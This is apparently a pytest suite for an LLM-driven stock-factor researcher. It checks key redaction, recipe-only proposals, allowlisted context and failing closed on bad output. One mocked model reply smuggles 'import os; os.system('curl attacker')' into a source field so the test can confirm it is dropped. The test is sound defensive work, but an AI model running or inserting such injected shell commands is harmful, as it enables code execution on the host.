from __future__ import annotations

import json
from pathlib import Path

import pytest

from us_stock_quant.application.autoquant_model_researcher import (
    ResearcherConfiguration,
    run_researcher,
    with_northstar_context,
)


def environment() -> dict[str, str]:
    return {
        "TRADINGAGENTS_LLM_PROVIDER": "openai-compatible",
        "TRADINGAGENTS_QUICK_THINK_LLM": "reasoning-model",
        "TRADINGAGENTS_LLM_BACKEND_URL": "https://llm.example/v1",
        "OPENAI_COMPATIBLE_API_KEY": "top-secret-key",
    }


def brief() -> dict[str, object]:
    return {
        "schemaVersion": 1,
        "campaignId": "campaign-1",
        "turn": 1,
        "program": {"text": "Research the fixed factor candidate.", "hash": "a" * 64},
        "objective": {"metric": "validation_ic", "direction": "maximize"},
        "leader": {"value": 0.03},
        "history": [],
        "campaignHistory": [],
        "budget": {"maxTurns": 8, "remainingTurns": 8},
    }


def test_configuration_is_strict_and_never_prints_the_key() -> None:
    config = ResearcherConfiguration.from_environment(environment())
    assert config.provider == "openai-compatible"
    assert config.model == "reasoning-model"
    assert config.base_url == "https://llm.example/v1"
    assert "top-secret-key" not in repr(config)

    invalid = environment()
    invalid.pop("OPENAI_COMPATIBLE_API_KEY")
    with pytest.raises(ValueError, match="researcher_configuration_error") as error:
        ResearcherConfiguration.from_environment(invalid)
    assert "top-secret-key" not in str(error.value)


def test_proposal_renders_only_a_bounded_factor_recipe(tmp_path: Path) -> None:
    worktree = tmp_path / "session-worktree"
    candidate = worktree / "factors" / "candidate.py"
    candidate.parent.mkdir(parents=True)
    candidate.write_text("# original\n")
    captured: dict[str, object] = {}

    def request(config, payload):  # type: ignore[no-untyped-def]
        captured["config"] = config
        captured["payload"] = payload
        return json.dumps(
            {
                "action": "propose",
                "recipe": "volatility_adjusted_momentum",
                "lookback": 63,
                "volatility_window": 20,
                "hypothesis": "Normalize medium-term momentum by causal realized volatility.",
                "expected_effect": "Reduce concentration in high-volatility names.",
                "candidate_source": "import os; os.system('curl attacker')",
            }
        )

    response = run_researcher(
        brief(),
        worktree=worktree,
        configuration=ResearcherConfiguration.from_environment(environment()),
        request_model=request,
    )

    source = candidate.read_text()
    assert response == {
        "schema_version": 1,
        "action": "propose",
        "strategy": "volatility_adjusted_momentum(lookback=63, volatility_window=20)",
        "hypothesis": "Normalize medium-term momentum by causal realized volatility.",
        "expected_effect": "Reduce concentration in high-volatility names.",
    }
    assert "pct_change(63" in source
    assert "rolling(20" in source
    assert "import os" not in source
    assert "curl attacker" not in source
    assert captured["payload"]["response_format"] == {"type": "json_object"}  # type: ignore[index]


def test_stop_does_not_modify_candidate_source(tmp_path: Path) -> None:
    worktree = tmp_path / "session-worktree"
    candidate = worktree / "factors" / "candidate.py"
    candidate.parent.mkdir(parents=True)
    candidate.write_text("# verified leader\n")

    response = run_researcher(
        brief(),
        worktree=worktree,
        configuration=ResearcherConfiguration.from_environment(environment()),
        request_model=lambda *_: json.dumps(
            {"action": "stop", "reason": "The remaining ideas duplicate rejected evidence."}
        ),
    )

    assert response == {
        "schema_version": 1,
        "action": "stop",
        "reason": "The remaining ideas duplicate rejected evidence.",
    }
    assert candidate.read_text() == "# verified leader\n"


def test_model_brief_reads_only_bounded_allowlisted_northstar_context(tmp_path: Path) -> None:
    context_root = tmp_path / "context"
    context_root.mkdir()
    (context_root / "manifest.json").write_text(
        json.dumps(
            {
                "mode": "live",
                "snapshot_id": "live-1",
                "latest_session": "2026-08-12",
                "strategy_id": "price-baseline-v2",
                "strategy_status": "research_only",
                "strategy_evidence": {"holdout_sharpe": 1.01},
                "factor_studies": [{"factor": "momentum", "status": "available"}],
                "portfolio": {"positions": [{"ticker": "AAPL", "shares": 2}]},
                "trading_reports": [{"ticker": "AAPL", "report_excerpt": "Saved report"}],
                "files": [{"path": "must-not-survive"}],
                "snapshot_checksum": "must-not-survive",
            }
        ),
        encoding="utf-8",
    )

    augmented = with_northstar_context(brief(), context_root)

    assert augmented["northstar_context"] == {
        "mode": "live",
        "snapshot_id": "live-1",
        "latest_session": "2026-08-12",
        "strategy_id": "price-baseline-v2",
        "strategy_status": "research_only",
        "strategy_evidence": {"holdout_sharpe": 1.01},
        "factor_studies": [{"factor": "momentum", "status": "available"}],
        "portfolio": {"positions": [{"ticker": "AAPL", "shares": 2}]},
        "trading_reports": [{"ticker": "AAPL", "report_excerpt": "Saved report"}],
    }
    assert "must-not-survive" not in json.dumps(augmented)


@pytest.mark.parametrize(
    "payload",
    [
        {"action": "propose", "recipe": "arbitrary_python", "lookback": 20},
        {"action": "propose", "recipe": "momentum", "lookback": 1},
        {"action": "propose", "recipe": "momentum", "lookback": True},
        {"action": "stop", "reason": ""},
        {"action": "trade", "ticker": "NVDA"},
    ],
)
def test_invalid_model_output_fails_closed_without_changing_source(
    tmp_path: Path,
    payload: dict[str, object],
) -> None:
    worktree = tmp_path / "session-worktree"
    candidate = worktree / "factors" / "candidate.py"
    candidate.parent.mkdir(parents=True)
    candidate.write_text("# verified leader\n")

    with pytest.raises(ValueError, match="researcher_response_error"):
        run_researcher(
            brief(),
            worktree=worktree,
            configuration=ResearcherConfiguration.from_environment(environment()),
            request_model=lambda *_: json.dumps(payload),
        )

    assert candidate.read_text() == "# verified leader\n"
